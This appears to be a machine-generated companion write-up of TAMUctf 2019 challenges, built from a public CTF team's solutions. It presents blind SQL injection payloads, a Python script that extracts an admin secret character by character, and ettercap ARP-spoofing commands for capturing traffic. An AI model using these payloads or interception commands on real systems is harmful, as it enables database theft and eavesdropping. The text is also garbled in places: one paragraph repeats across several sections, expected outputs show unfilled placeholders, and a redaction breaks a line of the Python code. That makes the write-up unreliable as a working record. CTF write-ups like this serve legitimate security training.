# TAMUctf 19

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3DC702358F90A8E9`
> Repository: balsn/ctf_writeup
> Original path: 20190223-tamuctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190223-tamuctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 20190223 Tamuctf
**Difficulty:** 

## Description

bookgin This is a blind SQL injection challenge. SQL syntax error: HTTP 200 true: HTTP 500 + Nice try, nothing to see here. false: HTTP 500 + Our search isn't THAT good... The HTTP status code is manipulated intentionally. My payload to retrive all the information: version: 5.7.25-0ubuntu0.18.04.2 Database: sqlidb Table: Search Columns: items Rows: Aggies, Trucks, and Eggs So where is the flag? Hmm... it takes me a few hours to realize that it's hided in the user() .... <REDACTED_FLAG>@localhost

## Concept

bookgin This is a blind SQL injection challenge. SQL syntax error: HTTP 200 true: HTTP 500 + Nice try, nothing to see here. false: HTTP 500 + Our search isn't THAT good... The HTTP status code is manipulated intentionally. My payload to retrive all the information: version: 5.7.25-0ubuntu0.18.04.2 Database: sqlidb Table: Search Columns: items Rows: Aggies, Trucks, and Eggs So where is the flag? Hmm... it takes me a few hours to realize that it's hided in the user() .... <REDACTED_FLAG>@localhost

## Objective

Reproduce the documented solution for TAMUctf 19 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bird Box Challenge
- Bird Box Challenge (command 2)
- 1337 Secur1ty
- 1337 Secur1ty (command 2)

## Tools

nmap, curl, python

## Phases

### analysis: Bird Box Challenge

bookgin This is a blind SQL injection challenge. SQL syntax error: HTTP 200 true: HTTP 500 + Nice try, nothing to see here. false: HTTP 500 + Our search isn't THAT good... The HTTP status code is manipulated intentionally. My payload to retrive all the information: version: 5.7.25-0ubuntu0.18.04.2 Database: sqlidb Table: Search Columns: items Rows: Aggies, Trucks, and Eggs So where is the flag? Hmm... it takes me a few hours to realize that it's hided in the user() .... <REDACTED_FLAG>@

```bash
curl "http://web2.tamuctf.com/Search.php?Search='%20or%20''='" -sD -
curl "http://web2.tamuctf.com/Search.php?Search='" -sD -
curl "http://web2.tamuctf.com/Search.php?Search=1" -sD -
```

### analysis: Bird Box Challenge (command 2)

bookgin This is a blind SQL injection challenge. SQL syntax error: HTTP 200 true: HTTP 500 + Nice try, nothing to see here. false: HTTP 500 + Our search isn't THAT good... The HTTP status code is manipulated intentionally. My payload to retrive all the information: version: 5.7.25-0ubuntu0.18.04.2 Database: sqlidb Table: Search Columns: items Rows: Aggies, Trucks, and Eggs So where is the flag? Hmm... it takes me a few hours to realize that it's hided in the user() .... <REDACTED_FLAG>@

Documented artifact:
' or (select (select column_name from ((select table_schema,table_name,column_name FROM information_schema.columns where table_schema!='mysql' and table_schema!='information_schema' and table_schema !='sys' and table_schema !='performance_schema') as foo)) like binary "items" ) and ''='

### analysis: 1337 Secur1ty

bookgin, KennyTseng Yey another SQL injnection challenge. To get the table names and column names first: My script to retrieve admin's secret:

<REDACTED_SECRET> artifact:
http://web6.tamuctf.com/message?id=' or ''='

### analysis: 1337 Secur1ty (command 2)

bookgin, KennyTseng Yey another SQL injnection challenge. To get the table names and column names first: My script to retrieve admin's secret:

<REDACTED_SECRET> artifact:
' or (select (select table_name from ((select table_schema,table_name,column_name FROM information_schema.columns where table_schema!='mysql' and table_schema!='information_schema' and table_schema !='sys' and table_schema !='performance_schema' and table_name != 'Messages' and table_name != 'Users') as foo) limit 1) like "foo%" ) and ''='

### analysis: 1337 Secur1ty (command 3)

bookgin, KennyTseng Yey another SQL injnection challenge. To get the table names and column names first: My script to retrieve admin's secret:

```python
#!/usr/bin/env python3

import requests
s = requests.session()
cookies = dict(userid='3', secret=<REDACTED_SECRET>')

t = ''
while True:
    for i in 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-.':
        print(t)
        payload = f'''
' or 
(select (select secret from Users where username = "1337-admin") like "{t+i}%")
 and ''='
'''.replace('\n', '')
        r = s.get('http://web6.tamuctf.com/message', params=dict(id=payload), cookies=cookies)
        if 'we need to talk about the cookies' in r.text:
            print(True)
            t+=i
            print(t)
            break
        elif '//' in r.text:
            print(False)
        else:
            print('syntax error')
```

### analysis: Copper

After connect VPN by sudo openvpn --config copper.ovpn, I scan the open subnet by nmap -privileged -v {target_ip}/28. Then, I use the commands below to catch and format the bridged packets. Just a peek over Sam.log.noheader Since the problem describe that the user typed the same commands below over and over, I guess they have something to do with the packet captured. Suprisingly, that's true. Therefore, I construct a mapping from character to HASH. Besides, we can view the content of monitor.txt

```bash
ettercap -T -t tcp -M arp:remote /{target_ip}// /{target_ip}// -L Sam
etterlog -n -s Sam.ecp -F tcp:{target_ip}:33230:{target_ip}:6023 >Sam.log.noheader
```

**Expected:** {target_ip}
8080/tcp open http-proxy

{target_ip}

### analysis: Copper (command 2)

After connect VPN by sudo openvpn --config copper.ovpn, I scan the open subnet by nmap -privileged -v {target_ip}/28. Then, I use the commands below to catch and format the bridged packets. Just a peek over Sam.log.noheader Since the problem describe that the user typed the same commands below over and over, I guess they have something to do with the packet captured. Suprisingly, that's true. Therefore, I construct a mapping from character to HASH. Besides, we can view the content of monitor.txt

Documented artifact:
YiqMxpZQz+5dPf+qELowBw== 
US5MJOeTx6L69iQT3Y8B9g== 
83jbJmmZc/RUXML8GcGuVg== 
h8zZvECdaFr730Mgo5EgYQ== 
YiqMxpZQz+5dPf+qELowBw== 
RdGNIA97r2yYuQsdXjbQGA== 
S+79/0xJH6oVAqvGSE+Vlw==

**Expected:** {target_ip}
8080/tcp open http-proxy

{target_ip}

### analysis: Copper (command 3)

After connect VPN by sudo openvpn --config copper.ovpn, I scan the open subnet by nmap -privileged -v {target_ip}/28. Then, I use the commands below to catch and format the bridged packets. Just a peek over Sam.log.noheader Since the problem describe that the user typed the same commands below over and over, I guess they have something to do with the packet captured. Suprisingly, that's true. Therefore, I construct a mapping from character to HASH. Besides, we can view the content of monitor.txt

```bash
ls -la
date > monitor.txt
echo "=========================================" >> monitor.txt
echo "ps -aux" >> monitor.txt
ps -aux >> monitor.txt
echo "=========================================" >> monitor.txt
echo "df -h" >> monitor.txt
df -h >> monitor.txt
cp ./monitor.txt /logs
exit
```

**Expected:** {target_ip}
8080/tcp open http-proxy

{target_ip}

## Failed Approaches / Negative Results

- XSS: No it's not. The message body escapes the html properly.
- SQL injection in registering, editing information, cookies

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190223-tamuctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190223-tamuctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
